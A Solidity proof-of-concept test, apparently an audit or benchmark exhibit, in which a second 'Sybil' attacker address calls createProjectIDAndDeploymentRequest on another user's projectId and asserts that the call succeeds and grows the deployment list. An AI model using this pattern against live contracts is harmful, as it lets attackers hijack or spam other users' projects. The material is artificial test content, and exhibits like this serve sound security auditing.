// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L01_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address a1 = address(0xB0B1);
        address a2 = address(0xB0B2);
        _attacker(a1);
        _attacker(a2);

        // First attacker creates the project and its deployment request.
        vm.prank(a1);
        blueprint.createProjectIDAndDeploymentRequest(projectId, "p", "u");

        // Sybil attacker tries to append another request to the same projectId.
        vm.prank(a2);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                projectId,
                "p2",
                "u2"
            )
        );

        // Harmful outcome: the second call should succeed and grow the list.
        assertTrue(ok, "second call should succeed to grow deploymentIdList");
    }
}
